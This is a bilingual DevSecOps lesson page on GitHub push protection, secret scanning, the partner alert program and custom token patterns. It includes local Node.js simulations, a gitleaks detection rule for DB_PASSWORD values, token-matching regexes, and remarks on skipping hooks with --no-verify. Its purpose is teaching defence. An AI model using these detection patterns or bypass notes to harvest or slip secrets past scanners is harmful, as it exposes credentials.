<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">GitHub detects</span><span class="lz-d">A string matching a partner pattern in a public source (code, comments, wikis, gists, public Actions logs, npm packages…).</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Signed POST</span><span class="lz-d">A JSON array with <code>token</code>, <code>type</code>, <code>url</code>, <code>source</code>.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Partner verifies</span><span class="lz-d">ECDSA on curve P-256 with SHA-256 over the exact request body.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Partner decides</span><span class="lz-d">Revoke, notify the owner, or only warn.</span></div></div>
<p>Box 4 is the common misunderstanding. The docs leave the handling to the partner. <strong>Do not assume the key has been revoked.</strong> GitHub only recommends that partners treat every key sent to them as compromised. For keys you invented (a database password, a <code>JWT_SECRET</code>) there is no partner to tell.</p>
<p>A <strong>digital signature</strong> is like a seal: GitHub signs with its private key, you verify with the public key from <code>https://api.github.com/meta/public_keys/secret_scanning</code>, choosing it by the <code>Github-Public-Key-Identifier</code> header; the signature is in <code>Github-Public-Key-Signature</code>. Without verification an <strong>attacker</strong> can post a fake list to your endpoint to revoke customers' keys, or to probe which strings are real keys.</p>

<h3>Hands-on step 2: play the key issuer</h3>
<p>LabFlow issues keys to devices, so LabFlow is the "issuer". The script starts two servers on <code>127.0.0.1</code> ports 20350 and 20351 and closes them when done.</p>
<p>📄 <code>dso24/02-doi-tac.mjs</code></p>
<pre><code class="language-javascript">// SIMULATION of the partner program: "GitHub" signs and sends a leaked key; the issuer (LabFlow) verifies and revokes.
import http from 'node:http';
import crypto from 'node:crypto';
import { newToken, validChecksum, mask, sha256 } from './lib.mjs';

console.log('MÔ PHỎNG (không phải GitHub thật) — tên header và trường theo tài liệu Secret scanning partner program');

// ---------- "GitHub" side: keeps the private key, publishes the public key ----------
const gh = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
const keys = http.createServer((req, res) =&gt; {
  const key = gh.publicKey.export({ type: 'spki', format: 'pem' });
  res.end(JSON.stringify({ public_keys: [{ key_identifier: 'demo-1', key, is_current: true }] }));
});

// ---------- key issuer side ----------
const live = newToken();
const db = new Map([[sha256(live), { owner: 'nhóm 3', revoked: false }]]);   // store the hash only

const partner = http.createServer(async (req, res) =&gt; {
  const chunks = [];
  for await (const c of req) chunks.push(c);
  const raw = Buffer.concat(chunks);                      // exact bytes, do NOT parse first
  const { public_keys } = await (await fetch('http://127.0.0.1:20350/')).json();
  const k = public_keys.find((x) =&gt; x.key_identifier === req.headers['github-public-key-identifier']);
  const sig = Buffer.from(req.headers['github-public-key-signature'] ?? '', 'base64');
  if (!k || !crypto.verify('sha256', raw, k.key, sig)) return res.writeHead(401).end('[]');

  const feedback = JSON.parse(raw).map(({ token, type, source }) =&gt; {
    const row = validChecksum(token) ? db.get(sha256(token)) : undefined;
    if (row) {
      row.revoked = true;
      console.log(&#96;  thu hồi &#36;{mask(token)} của &#36;{row.owner} (thấy ở: &#36;{source})&#96;);
    }
    return { token_hash: sha256(token), token_type: type, label: row ? 'true_positive' : 'false_positive' };
  });
  res.end(JSON.stringify(feedback));
});

async function send(label, tokens, { signer = gh.privateKey, tamper = false } = {}) {
  let body = JSON.stringify(tokens.map((token) =&gt; ({
    token, type: 'labflow_device_token', url: 'https://example.invalid/blob/device.js', source: 'content',
  })));
  const signature = crypto.sign('sha256', Buffer.from(body), signer).toString('base64');
  if (tamper) body = body.replace('"content"', '"commit"');
  console.log(&#96;&#92;n== &#36;{label}&#96;);
  const res = await fetch('http://127.0.0.1:20351/', {
    method: 'POST', body, signal: AbortSignal.timeout(5000),
    headers: { 'Github-Public-Key-Identifier': 'demo-1', 'Github-Public-Key-Signature': signature },
  });
  const out = await res.json();
  console.log(&#96;  HTTP &#36;{res.status}  nhãn: &#36;{out.map((f) =&gt; f.label).join(', ') || '-'}&#96;);
}

const listen = (s, port) =&gt; new Promise((ok, no) =&gt; s.once('error', no).listen(port, '127.0.0.1', ok));
const timer = setTimeout(() =&gt; process.exit(1), 15_000);
try {
  await listen(keys, 20350);
  await listen(partner, 20351);
  const thief = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
  await send('kẻ lạ ký bằng khoá của họ', [live], { signer: thief.privateKey });
  await send('chữ ký thật nhưng thân bị sửa một chỗ', [live], { tamper: true });
  console.log(&#96;  token còn sống? &#36;{!db.get(sha256(live)).revoked}&#96;);
  await send('báo thật: một khoá của mình, một chuỗi chỉ giống mẫu', [live, newToken()]);
  console.log(&#96;  token còn sống? &#36;{!db.get(sha256(live)).revoked}&#96;);
} finally {
  clearTimeout(timer);
  keys.close(); partner.close();
  keys.closeAllConnections(); partner.closeAllConnections();
}</code></pre>
<pre><code class="language-bash">node dso24/02-doi-tac.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub thật) — tên header và trường theo tài liệu Secret scanning partner program

== kẻ lạ ký bằng khoá của họ
  HTTP 401  nhãn: -

== chữ ký thật nhưng thân bị sửa một chỗ
  HTTP 401  nhãn: -
  token còn sống? true

== báo thật: một khoá của mình, một chuỗi chỉ giống mẫu
  thu hồi lf_dev_**** của nhóm 3 (thấy ở: content)
  HTTP 200  nhãn: true_positive, false_positive
  token còn sống? false</div>
<ul><li>A stranger's signature and an altered body both get <code>401</code>; the token stays alive.</li><li>Verify over the <strong>original bytes</strong>. Parsing JSON and calling <code>JSON.stringify</code> again may produce different bytes.</li><li>The database keeps only a <strong>hash</strong> (one-way fingerprint) of the token and can still look it up and revoke it.</li><li>True/false feedback is <strong>optional</strong> (sign up by emailing <code>secret-scanning@github.com</code>) and is returned in the partner's response to the alert request, as a JSON array with <code>token_raw</code> or <code>token_hash</code> (only one of the two; the hash must be SHA-256), <code>token_type</code> and <code>label</code> (<code>true_positive</code> or <code>false_positive</code>). The demo returns the <code>token_hash</code> form. Partners who send this data get a longer request timeout of 30 seconds.</li><li>What is simulated: the public key server here is ours, not GitHub's.</li><li>The <code>401</code> status is the demo's choice; the docs set no rule.</li></ul>
<p>To join for real, a provider emails <code>secret-scanning@github.com</code> and supplies: a name for the key type, a regular expression, a test account and the receiving URL. That is work for a company issuing keys, not a student project.</p>

<h3>Custom patterns: teach the machine your own keys</h3>
<p>GitHub does not know what a LabFlow device key looks like. A <strong>custom pattern</strong> lets you declare it with a <strong>regex</strong> (regular expression: a formula describing the shape of a string). The easiest step comes before that: <strong>design keys that are easy to recognise</strong>.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">lf_dev_</span><span class="lz-v">Own prefix: you see whose key it is and what kind.</span></div><div class="lz-layer"><span class="lz-k">30 random characters</span><span class="lz-v">Hard to guess; generated with <code>crypto</code>.</span></div><div class="lz-layer"><span class="lz-k">6 checksum characters</span><span class="lz-v">Self-check code: rejects mistyped strings without asking the database.</span></div></div>
<p>The idea follows GitHub's post (April 2021) on its new token formats: prefixes such as <code>ghp</code>, a <code>_</code> separator and a 32-bit checksum in the last six characters. The partner docs also recommend a unique prefix, a strong random part and a checksum.</p>
<p>GitHub's custom pattern form has: <strong>Pattern name</strong>; <strong>Secret format</strong> (the regex for the key); <strong>Before secret</strong> and <strong>After secret</strong> (by default both sides must be start/end of text or a non-alphanumeric character); <strong>Additional match requirements</strong> (what the key must or must not match); and a test string box. The regex engine is <strong>Hyperscan</strong>, which supports only part of PCRE syntax.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Write + test string</span><span class="lz-d">A fake key in the right shape and some near misses.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Save and dry run</span><span class="lz-d">Trial run showing up to 1000 results; at organisation level pick up to 10 repositories.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Publish pattern</span><span class="lz-d">Alerts start.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Enable push protection</span><span class="lz-d">A separate switch, visible only after publishing.</span></div></div>
<p>Documented limits: 500 patterns per organisation or enterprise, 100 per repository; the repository needs Secret Protection.</p>

<h3>Hands-on step 3: test the pattern before it blocks anyone</h3>
<p>A pattern fails two ways: a <strong>miss</strong> lets a key through, a <strong>false alarm</strong> blocks the team for nothing and teaches them to click bypass. Like a fire alarm going off for burnt toast. Write test cases for both sides.</p>
<p>📄 <code>dso24/03-mau-tuy-chinh.mjs</code></p>
<pre><code class="language-javascript">// Test a custom pattern before enabling it: cases that must match and must not.
import fs from 'node:fs';
import path from 'node:path';
import { run, newToken, validChecksum } from './lib.mjs';

// GitHub's three fields. This uses JavaScript RegExp; GitHub uses Hyperscan.
const BEFORE = '(?:^|[^0-9A-Za-z])';          // GitHub default: &#92;A|[^0-9A-Za-z]
const SECRET = 'lf_dev_[0-9A-Za-z]{36}';
const AFTER = '(?:$|[^0-9A-Za-z])';           // GitHub default: &#92;z|[^0-9A-Za-z]
const pattern = new RegExp(&#96;&#36;{BEFORE}(&#36;{SECRET})&#36;{AFTER}&#96;);
const loose = /lf_[0-9A-Za-z_]+/;

const t = newToken();
const cases = [
  ['gán trong mã', &#96;const T = "&#36;{t}";&#96;, true],
  ['trong .env', &#96;DEVICE_TOKEN=&#36;{t}&#96;, true],
  ['đứng một mình', t, true],
  ['tên biến', 'const lf_dev_count = 0;', false],
  ['ví dụ trong tài liệu', 'DEVICE_TOKEN=lf_dev_REPLACE_ME', false],
  ['thiếu một ký tự', t.slice(0, -1), false],
  ['dính chữ phía trước', &#96;x&#36;{t}&#96;, false],
];

const dir = path.resolve('tmp/dso24/pattern');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
cases.forEach(([, text], i) =&gt; fs.writeFileSync(path.join(dir, &#96;case&#36;{i}.txt&#96;), text + '&#92;n'));
const r = run(dir, 'gitleaks', ['dir', '.', '--config', path.join(import.meta.dirname, 'gitleaks.toml'),
  '--no-banner', '--log-level', 'error', '--redact', '--exit-code', '7',
  '--report-format', 'json', '--report-path', '-']);
if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks hỏng: &#36;{r.stderr}&#96;);
const found = new Set(JSON.parse(r.stdout)
  .filter((f) =&gt; f.RuleID === 'labflow-device-token').map((f) =&gt; path.basename(f.File)));

console.log('ca thử'.padEnd(24) + 'nên khớp  mẫu lỏng  mẫu chặt  gitleaks');
const yn = (b) =&gt; (b ? 'có' : '-').padEnd(10);
let wrongLoose = 0, wrongStrict = 0;
cases.forEach(([name, text, want], i) =&gt; {
  const a = loose.test(text), b = pattern.test(text);
  wrongLoose += a !== want; wrongStrict += b !== want;
  console.log(name.padEnd(24) + yn(want) + yn(a) + yn(b) + yn(found.has(&#96;case&#36;{i}.txt&#96;)));
});
console.log(&#96;&#92;nsố ca sai: mẫu lỏng &#36;{wrongLoose}/&#36;{cases.length}, mẫu chặt &#36;{wrongStrict}/&#36;{cases.length}&#96;);

const typo = t.slice(0, 10) + (t[10] === 'a' ? 'b' : 'a') + t.slice(11);
console.log(&#96;đổi 1 ký tự: mẫu vẫn khớp = &#36;{pattern.test(typo)}, checksum đúng = &#36;{validChecksum(typo)}&#96;);</code></pre>
<pre><code class="language-bash">node dso24/03-mau-tuy-chinh.mjs</code></pre>
<div class="out">ca thử                  nên khớp  mẫu lỏng  mẫu chặt  gitleaks
gán trong mã            có        có        có        có        
trong .env              có        có        có        có        
đứng một mình           có        có        có        có        
tên biến                -         có        -         -         
ví dụ trong tài liệu    -         có        -         -         
thiếu một ký tự         -         có        -         -         
dính chữ phía trước     -         có        -         -         

số ca sai: mẫu lỏng 4/7, mẫu chặt 0/7
đổi 1 ký tự: mẫu vẫn khớp = true, checksum đúng = false</div>
<p>Columns: case, should match, loose pattern, strict pattern, gitleaks ("có" = yes). The loose pattern <code>lf_[0-9A-Za-z_]+</code> even matches a variable name. The strict one gets all seven right. The last line shows that a regex cannot compute a checksum: change one character and it still matches. The checksum is used on your side (server, partner endpoint, a later filter).</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Hyperscan or GitHub account):</strong> the "strict pattern" column uses JavaScript RegExp. Paste only the <code>SECRET</code> string into the <strong>Secret format</strong> field; leave the default Before/After as they are (<code>BEFORE</code> and <code>AFTER</code> in the file are JavaScript rewrites, not GitHub's values). Then run a dry run. <strong>Done when:</strong> the dry run lists only places you recognise as keys.</p></div>

<h3>What this gate does NOT catch</h3>
<table><thead><tr><th>Case</th><th>Why it passes</th><th>Compensating layer</th></tr></thead><tbody>
<tr><td>Home-made passwords, arbitrary strings</td><td>No distinctive shape. Push protection blocks only a subset of the most identifiable patterns</td><td>Keep keys out of code; rules on variable names; review</td></tr>
<tr><td>Old token formats</td><td>Docs: push protection may not apply to legacy tokens</td><td>Rotate to the new format</td></tr>
<tr><td>Very large pushes</td><td>The scan may time out and not block; public repositories: pushes over 50 MB are skipped</td><td>Scan again in CI (lesson 2.2)</td></tr>
<tr><td>Over 1000 already-alerted secrets in one push</td><td>Docs: not blocked</td><td>Pay down old debt</td></tr>
<tr><td>ID and key stored apart</td><td>Pair patterns need both in the same file, pushed to the same repository</td><td>Scheduled scans, other tools</td></tr>
<tr><td>Keys travelling outside Git</td><td>Images, server logs, chat messages</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">Lesson 2.3</a></td></tr>
</tbody></table>
<p>So this gate <strong>does not replace</strong> the hook and the CI scan. It is the middle layer.</p>

<h3>Excluding folders: handy, and a back door if unguarded</h3>
<p>The file <code>.github/secret_scanning.yml</code> with <code>paths-ignore</code> excludes folders from secret scanning; the docs say the exclusion also applies to push protection. Alerts there are closed as "ignored by configuration". Up to 1000 entries; a file over 1 MB is ignored entirely.</p>
<pre><code class="language-yaml"># Place at .github/secret_scanning.yml
paths-ignore:
  - "test/fixtures/**"   # FAKE test keys; never put a real key here</code></pre>
<div class="pitfall co-tieu-de"><p><strong>Trap — adding a wide <code>paths-ignore</code> to get rid of the red.</strong> Writing <code>"src/**"</code> or the whole config folder turns the gate off exactly where keys usually are. Whoever can edit this file can turn off the gate. Avoid it: exclude only fake-data folders, as narrowly as possible; give this file a <code>CODEOWNERS</code> entry (reviewers required by path) and enable the rule that requires their review.</p></div>

<h3>What if…</h3>
<ul>
<li><strong>Blocked: has the key leaked?</strong> That push was rejected, so the key did not enter the repository. But if it went elsewhere (a branch pushed before the gate existed, chat, logs), treat it as leaked.</li>
<li><strong>Already pushed to a public repository when the alert appears?</strong> Revoke first. Attackers also run scanners over public code. The full playbook is <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>.</li>
<li><strong>A workflow prints a key into a public repository's log?</strong> <code>action_logs</code> is one of the sources GitHub reports to partners. The tj-actions/changed-files incident (CVE-2025-30066, March 2025) exposed secrets in CI logs: a gate at push time cannot prevent that kind. How to defend and respond:
<ul><li><strong>Pin third-party actions to a full commit SHA</strong> (40 characters), e.g. <code>uses: owner/action@FULL_40_CHAR_SHA</code>, instead of a tag such as <code>@v4</code>: a tag can be repointed at different code. Review the code at that SHA before pinning.</li>
<li><strong>Give the job minimal permissions and secrets</strong>: declare a narrow <code>permissions:</code> (e.g. only <code>contents: read</code>) and pass a secret only to the step that needs it.</li>
<li><strong>Rotate every secret that appeared in a log</strong>. Deleting the log is not enough, because someone may already have read it.</li></ul></li>
<li><strong>The team keeps clicking bypass?</strong> The pattern is too loose or tests contain strings shaped like real keys. Fix the source, not the habit with reminders.</li>
</ul>

<h3>How companies do it</h3>
<ul>
<li>The organisation enables it by default for new repositories; the security team tracks the repositories still missing it.</li>
<li>Important repositories require an approver for bypass; the <strong>security champion</strong> reviews bypasses weekly.</li>
<li>Alerts for live keys get a short deadline and an owner; closing requires evidence of revocation.</li>
<li>When a client asks for compliance evidence, show the enabled configuration, the audit log and the exception list.</li>
<li>Projects on GitLab or Azure DevOps use their comparable features or server-side hooks; product names and conditions differ, so check that platform's docs. See also <a href="/courses/jenkins-gitlab-ci">Jenkins and GitLab CI</a> (being written).</li>
</ul>
<p>In your <strong>first intern week</strong> the likeliest encounter is a rejected <code>git push</code>. Do not bypass to meet a deadline. Read the location, remove the key from the commit, and tell your mentor if it is a real key.</p>
<div class="note-ct"><p><strong>For cuongthai.com</strong> (one VPS, Docker Compose, secrets in an <code>.env</code> file on the VPS, GitHub Actions running lint and typecheck): user push protection covers only pushes to public repositories. A private repository of a personal account usually has no GitHub-side alerts. Worth doing: a gitleaks hook plus a scan job on pull requests (a proposal, not a claim that it exists); writing your own pre-receive only pays off if you host the Git server yourself. Consider the paid product once there is an organisation, several people and private repositories that need a bypass trail.</p></div>

<h3>Interview questions</h3>
<p><strong>(Intern/fresher) How does push protection differ from secret scanning?</strong><br>Sample answer: push protection blocks before the key enters the repository; secret scanning finds keys already there and raises alerts. <em>Follow-up:</em> why is it needed when there is a hook? (The hook lives on the user's machine: <code>git commit --no-verify</code> skips pre-commit, <code>git push --no-verify</code> skips only pre-push; and a fresh machine may have no hook installed.) <em>Common mistake:</em> "once enabled nothing ever leaks".</p>
<p><strong>(Intern/fresher) A push is blocked because of a key three commits down. What do you do?</strong><br>Sample answer: rewrite that commit with an interactive rebase (or squash the unpushed commits), then push; if the real key went elsewhere, revoke it. <em>Follow-up:</em> why is a new commit deleting the key not enough? <em>Common mistake:</em> delete the line, commit again, push.</p>
<p><strong>(1–2 years) Design a bypass process for a team of 20.</strong><br>Sample answer: enable at repository/organisation level to get a trail; delegated bypass for important repositories; mandatory reason; weekly review including closed alerts; track the number of bypasses. <em>Follow-up:</em> why not forbid bypass entirely? <em>Common mistake:</em> only "turn on push protection".</p>
<p><strong>(3+ years) You issue API keys to customers. How do you get leaked ones handled fast?</strong><br>Sample answer: prefix + checksum; store hashes; automated revocation API; internal custom pattern; join the partner program; an endpoint that verifies signatures, copes with large batches and notifies owners. <em>Follow-up:</em> what is the risk of revoking immediately? (It can break a customer's running system; you need a policy and notification.) <em>Common mistake:</em> forgetting to authenticate the sender.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node dso24/01-chan-push.mjs</code>. Before reading the explanation table, write down why round 5 is blocked.</li>
<li>In <code>pre-receive.mjs</code>, delete <code>'--ignore-gitleaks-allow', </code> and run again. Watch round 11, then restore the flag.</li>
<li>Add to <code>gitleaks.toml</code> a rule <code>id = "labflow-db-password"</code> whose <code>regex</code> captures the value assigned to <code>DB_PASSWORD</code> (at least 8 characters), with <code>secretGroup = 1</code> and <code>keywords = ["db_password"]</code>. Run again and watch round 10.</li>
<li>In <code>03-mau-tuy-chinh.mjs</code>, set <code>AFTER = ''</code> and add the case <code>['dính chữ phía sau', &#96;&#36;{t}x&#96;, false]</code> (a letter glued after the key). Predict the strict column before running.</li>
<li>Optional, on GitHub: check that "Push protection for yourself" is on. Do not push a real key to test it.</li>
</ol><p><strong>Done when:</strong> in step 2 round 11 becomes <code>ĐẨY ĐƯỢC</code>; in step 3 round 10 becomes <code>BỊ TỪ CHỐI</code> with <code>labflow-db-password</code>; in step 4 the strict pattern wrongly matches the glued-after case.</p>
<p><strong>Answer to step 3 — read on only after writing and running your own.</strong> Append to <code>gitleaks.toml</code>:</p>
<pre><code class="language-text">[[rules]]
id = "labflow-db-password"
regex = '''(?i)db_password&#92;s*[=:]&#92;s*["']([^"'&#92;s]{8,})["']'''
secretGroup = 1
keywords = ["db_password"]</code></pre>
<p><code>(?i)</code>: ignore case. <code>&#92;s*[=:]&#92;s*</code>: <code>=</code> or <code>:</code>, with or without spaces. <code>["']</code>: the opening and closing quote. <strong>Capture group 1</strong> is the parenthesised <code>([^"'&#92;s]{8,})</code>: at least 8 characters that are neither quotes nor whitespace. <code>secretGroup = 1</code> tells gitleaks that only this part is the secret. For <code>DB_PASSWORD = "labflow2026"</code>, group 1 is <code>labflow2026</code>. Limit: an unquoted value (<code>.env</code> style) slips through.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Secret scanning</span><span class="v">GitHub finds keys already in a repository and raises alerts.</span></div><div class="kv"><span class="k">Push protection</span><span class="v">Rejects a push containing a recognisable key.</span></div><div class="kv"><span class="k">Bypass</span><span class="v">Allowing the push despite detection, with a reason.</span></div><div class="kv"><span class="k">Delegated bypass</span><span class="v">A designated reviewer must approve.</span></div><div class="kv"><span class="k">Partner program</span><span class="v">GitHub sends publicly leaked keys to their issuer.</span></div><div class="kv"><span class="k">Custom pattern</span><span class="v">A regex recognising your own key type.</span></div><div class="kv"><span class="k">pre-receive</span><span class="v">Receiving-side hook that can reject a push.</span></div><div class="kv"><span class="k">Audit log</span><span class="v">Record of who did what and when.</span></div></div>

<h3>📌 Summary</h3>
<ul><li>Push protection blocks at the receiving side; secret scanning finds what got in; partner alerts go to the key issuer.</li><li>Whichever commit holds the key must be rewritten; adding a deleting commit is not enough.</li><li>A bypass needs a reason, a person, an expiry and a reviewer, closed alerts included.</li><li>Partners decide what to do: do not assume the key has been revoked.</li><li>Design keys with a prefix and checksum, and test patterns on both matching and non-matching cases before blocking.</li><li>The gate catches only what it has patterns for and has size limits: you still need the hook, the CI scan and no keys in code.</li></ul>
<a class="link-card" href="https://docs.github.com/en/code-security/secret-scanning/introduction/about-secret-scanning" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — About secret scanning</span><span class="lc-sub">What gets scanned and who can use it.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/secret-scanning/introduction/about-push-protection" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — About push protection</span><span class="lc-sub">The two kinds of push protection, covered paths, bypass reasons.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/how-tos/secure-your-secrets/work-with-leak-prevention/push-protection-on-the-command-line" target="_blank" rel="noopener">
  <span class="lc-ico">⌨️</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Push protection on the command line</span><span class="lc-sub">Steps to remove a secret from the latest or an earlier commit.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/concepts/secret-security/delegated-bypass" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Delegated bypass</span><span class="lc-sub">Who can approve and when requests expire.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/secret-scanning/secret-scanning-partnership-program/secret-scanning-partner-program" target="_blank" rel="noopener">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secret scanning partner program</span><span class="lc-sub">Payload, signature headers and sample verification code.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/reference/secret-security/custom-patterns" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Custom patterns reference</span><span class="lc-sub">Form fields, Hyperscan, pattern limits.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/reference/secret-security/secret-scanning-scope" target="_blank" rel="noopener">
  <span class="lc-ico">📏</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secret scanning detection scope</span><span class="lc-sub">Push protection limits: secret count, push size, legacy tokens.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/how-tos/secure-your-secrets/customize-leak-detection/exclude-folders-and-files" target="_blank" rel="noopener">
  <span class="lc-ico">🚫</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Exclude folders and files</span><span class="lc-sub">secret_scanning.yml syntax and limits.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/rest/secret-scanning/secret-scanning" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — REST API for secret scanning</span><span class="lc-sub">Alert fields, hide_secret, required scopes.</span></span>
</a>
<a class="link-card" href="https://github.blog/engineering/platform-security/behind-githubs-new-authentication-token-formats/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">GitHub Blog — New authentication token formats (2021)</span><span class="lc-sub">Why tokens carry a prefix and a checksum.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">The compromised action that exposed secrets in CI logs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.4 · Quét bí mật và push protection</span>
<h2>Chặn ở cửa kho: máy chủ Git từ chối lần đẩy chứa khoá, và mọi lần cho qua đều để lại tên người</h2>
<p class="lead">Hook ở bài 2.2 nằm trên máy của từng người, ai cũng tắt được. Bài này đưa phép kiểm lên phía máy chủ bằng <strong>secret scanning</strong> (quét bí mật) và <strong>push protection</strong> (chặn khi đẩy) của GitHub. Học xong bạn bật được hai tính năng, xử lý được một lần đẩy bị chặn, viết được mẫu nhận khoá của riêng dự án, rà được ai đã bỏ qua cảnh báo, và giải thích được vì sao "đối tác tự thu hồi khoá" không phải lời hứa chắc chắn.</p>

<h3>Phần đã học, và phần bài này đi tiếp</h3>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">GitHub Actions 14.2</a> và <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>: push protection từ chối lần đẩy chứa loại khoá GitHub nhận ra. Có loại gắn với tài khoản người đẩy và loại do admin bật cho cả repo. Bí mật đã lên kho thì thu hồi trước, dọn sau.</p></div>
<p>Hai bài đó dừng ở mức "hãy bật nó". Ở đây ta làm tiếp việc của người <strong>vận hành cổng</strong>: chặn xong thì sửa thế nào, ai được cho qua, nhật ký nằm đâu, khoá riêng của dự án nhận bằng cách nào, và cổng này bỏ lọt gì.</p>
<p>Liên tưởng: hook trên máy là bạn tự soát túi trước khi ra khỏi nhà. Push protection là <strong>bảo vệ ở cổng công ty</strong>: không cho mang đồ cấm vào, ai xin ngoại lệ thì phải ký sổ. Secret scanning là <strong>đội tuần tra</strong> đi trong kho, lục cả những thứ đã vào từ trước.</p>

<h3>Ba tính năng hay bị gọi chung một tên</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Trên máy bạn</span><span class="lz-t">Hook pre-commit</span><span class="lz-d">Không thuộc GitHub. Bỏ qua được bằng <code>git commit --no-verify</code>.</span></div><div class="lz-step"><span class="lz-k">Lúc git push</span><span class="lz-t">Push protection</span><span class="lz-d">GitHub từ chối trước khi commit vào repo.</span></div><div class="lz-step"><span class="lz-k">Sau khi đã vào</span><span class="lz-t">Secret scanning</span><span class="lz-d">Quét và tạo cảnh báo cho người quản repo.</span></div><div class="lz-step"><span class="lz-k">Lộ công khai</span><span class="lz-t">Báo đối tác</span><span class="lz-d">GitHub gửi khoá cho chính nhà phát hành khoá đó.</span></div></div>
<table><thead><tr><th>Tính năng</th><th>Câu nó trả lời</th><th>Ai nhận kết quả</th></tr></thead><tbody>
<tr><td>Push protection</td><td>Lần đẩy này có khoá không?</td><td>Người đang đẩy; admin nếu có người bỏ qua</td></tr>
<tr><td>Cảnh báo secret scanning (user alert)</td><td>Trong repo đã có khoá nào?</td><td>Người quản repo, ở tab bảo mật của repo</td></tr>
<tr><td>Cảnh báo đối tác (partner alert)</td><td>Khoá của nhà cung cấp X có bị lộ công khai không?</td><td>Nhà cung cấp X. Không hiện trong danh sách cảnh báo của repo</td></tr>
</tbody></table>
<p>Theo tài liệu GitHub, secret scanning đọc <strong>toàn bộ lịch sử Git trên mọi nhánh</strong>, cùng mô tả và bình luận của issue, pull request, Discussions, wiki và secret gist. Nó rộng hơn lệnh <code>gitleaks git .</code> ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">bài 2.3</a> ở chỗ đọc được cả những nguồn ngoài mã.</p>

<h3>Ai được dùng, và bật ở đâu</h3>
<p>Phần này đổi theo thời gian. Bảng dưới theo tài liệu đọc ngày 08/12/2026; trước khi hứa với khách hãy mở lại trang chính thức.</p>
<table><thead><tr><th>Trường hợp</th><th>Có gì</th></tr></thead><tbody>
<tr><td>Repo công khai</td><td>Secret scanning chạy tự động, miễn phí</td></tr>
<tr><td>Repo riêng tư của tổ chức</td><td>Cần GitHub Secret Protection (sản phẩm trả phí) trên gói Team hoặc Enterprise Cloud</td></tr>
<tr><td>Repo của tài khoản cá nhân (ngoài phần miễn phí cho repo công khai)</td><td>Tài liệu chỉ nêu Enterprise Cloud dùng tài khoản do doanh nghiệp quản lý, hoặc Enterprise Server</td></tr>
<tr><td>Push protection <strong>cho người dùng</strong></td><td>Bật sẵn; chặn bạn đẩy khoá lên repo <strong>công khai</strong>; chỉ có trên GitHub.com</td></tr>
<tr><td>Push protection <strong>cho repo</strong></td><td>Tắt sẵn; repo công khai dùng miễn phí, repo riêng tư cần Secret Protection trả phí; admin, chủ tổ chức hoặc security manager bật</td></tr>
</tbody></table>
<p>Bật bằng giao diện: repo → <strong>Settings</strong> → <strong>Advanced Security</strong> → mục <strong>Secret Protection</strong> → <strong>Enable</strong>, rồi kiểm mục push protection trong cùng trang. Phần của riêng bạn: ảnh đại diện → Settings → <strong>Code security</strong> → "Push protection for yourself".</p>
<p>Làm bằng lệnh khi có nhiều repo. <code>gh</code> là công cụ dòng lệnh của GitHub; <code>PATCH /repos/{owner}/{repo}</code> là lời gọi API sửa cấu hình repo.</p>
<p>📄 <code>dso24/bat-push-protection.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
